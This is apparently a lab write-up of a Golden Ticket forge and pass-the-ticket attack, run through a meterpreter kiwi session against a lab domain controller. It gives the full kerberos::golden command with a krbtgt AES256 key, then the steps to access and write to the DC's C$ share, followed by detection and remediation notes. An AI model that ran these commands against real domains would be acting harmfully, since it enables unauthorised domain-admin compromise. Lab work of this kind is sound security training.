# Windows-Side Ticket Injection (Pass-the-Ticket)

**Task 10**
**Technique:** T1550.003 Use Alternate Authentication Material: Pass the Ticket (with T1558.001 Golden Ticket for the forge)
**Attacker:** meterpreter foothold on ws-19-win11 (local administrator) · **DC:** ws08-dc `192.168.77.53`

## Overview

Every ticket attack so far ran from Kali. Real post-exploitation also happens on the victim itself, inside the interactive session. This task performs the same Golden Ticket from the attacker's actual position, the compromised workstation, and injects the forged ticket into a live logon session (pass-the-ticket) so that every subsequent command from that session authenticates as the domain Administrator.

Rather than log in over RDP or run `mimikatz.exe` from a console (which hangs on this lab image's console subsystem), the attack was driven through the existing meterpreter C2 using its in-memory mimikatz extension, `kiwi`. This is both a realistic approach, since an operator works through the C2 rather than an interactive login, and it avoids the console hang because kiwi runs through the Meterpreter API instead of a console process. Forging and injecting a Golden Ticket requires no special privilege, as it only crafts a ticket and submits it to the current session, so it runs straight from the foothold. As in the earlier ticket tasks, the AES256 key is used because this KDC rejects RC4, and no `faketime` is needed here because the domain-joined workstation is already clock-synced to the DC.

## Steps

### 1. Load the kiwi extension

From the meterpreter session on the foothold:

```
load kiwi
```

<img width="672" height="189" alt="loading the kiwi extension in the meterpreter session" src="https://github.com/user-attachments/assets/ee3f4d3c-9f32-43e0-9d14-1049979954f4" />

### 2. Forge and inject the Golden Ticket (pass-the-ticket)

`kerberos::golden` with `/ptt` forges the ticket and injects it into the logon session the meterpreter process runs in, in one step:

```
kiwi_cmd "kerberos::golden /user:Administrator /domain:ws08.local /sid:S-1-5-21-308431957-3598334045-657958698 /aes256:e6c098c63b3bdda30bfc64da76890b37dd10608adc2fb556feb534b921ca2e30 /groups:512 /ptt"
shell
```

<img width="1940" height="416" alt="kiwi forging the golden ticket with ptt and dropping into a shell" src="https://github.com/user-attachments/assets/8f3229b7-e92e-4951-9588-40eda8ad950e" />

Dropping to `shell` from the same meterpreter session gives a `cmd` that is a child of that process, so it inherits the logon session the ticket was injected into.

### 3. Verify the ticket is in the cache

```
klist
```

<img width="707" height="326" alt="klist showing the forged ws08.local Administrator ticket in the cache with a 10-year lifetime" src="https://github.com/user-attachments/assets/9192d2b0-1fea-43da-af3c-11d3d00e28ac" />

`klist` shows the forged ticket for `ws08.local\Administrator` against `krbtgt/ws08.local`, with the tell-tale multi-year lifetime. This is the operator's confirmation and what a forensic analyst would recover from the session's ticket cache.

### 4. Act as the domain Administrator

With the ticket in the session, network actions present it automatically, with no prompt and no password:

```
dir \\ws08-dc\c$
```

<img width="537" height="358" alt="listing the DC C$ share from the foothold session using the injected ticket" src="https://github.com/user-attachments/assets/67c68ba0-290a-403a-a298-2d7ad583c0e7" />

### 5. Write the proof artifact to the DC

```
echo ws08 golden ticket proof > \\ws08-dc\c$\golden.txt
dir \\ws08-dc\c$\golden.txt
```

<img width="649" height="273" alt="writing golden.txt to the DC C$ and confirming it with dir" src="https://github.com/user-attachments/assets/43bca490-4809-458a-befa-6d184bf7c366" />

The file written to the DC's `C$` confirms write access as the domain Administrator from the workstation foothold.

## Explanation

`/ptt` (pass-the-ticket) writes the forged ticket into the current logon session's in-memory cache. From that point every network action in the session, such as `dir \\ws08-dc\c$`, `net user`, or `schtasks`, presents the ticket automatically, with no tooling prompts and no passwords. `klist` is both the operator's verification and a defender's gift: it shows the forged ticket sitting in the cache with its impossible lifetime, which is exactly what memory forensics and ticket dumps recover. The deliberate `golden.txt` write to the DC's `C$` cuts both ways, serving as proof for this report and as an artifact for the incident responders in the detection task.

## Does injecting a ticket leave more evidence than using a Kali ccache?

Injecting a ticket places it into the victim's live logon session in memory, where `klist`, memory forensics, and ticket-cache dumps all find it directly on the host. The activity also leaves host-side and DC-side artifacts: the `golden.txt` file on the DC and a service-side logon for the Administrator identity. A ccache sitting in a file on Kali never touches the victim's memory and leaves no local residency on the target, so the Kali-side approach is quieter on the host even though both ultimately present the same forged ticket to the DC.

## Remediation

- **Cleanup and detection on the host:** log off or `klist purge` injected sessions during remediation, and scan live ticket caches for impossible lifetimes and unknown or nonexistent users. The presence of such a ticket is the artifact.
- **Upstream fix:** because this is a Golden Ticket, the durable fix is the `krbtgt` double rotation from Task 8, since injecting it on the workstation does not change the fact that it is signed with the stolen `krbtgt` key.
- **File and logon auditing:** alert on unexpected writes to administrative shares such as the DC `C$`, and on logons for the Administrator account with no corresponding interactive or network authentication pedigree.
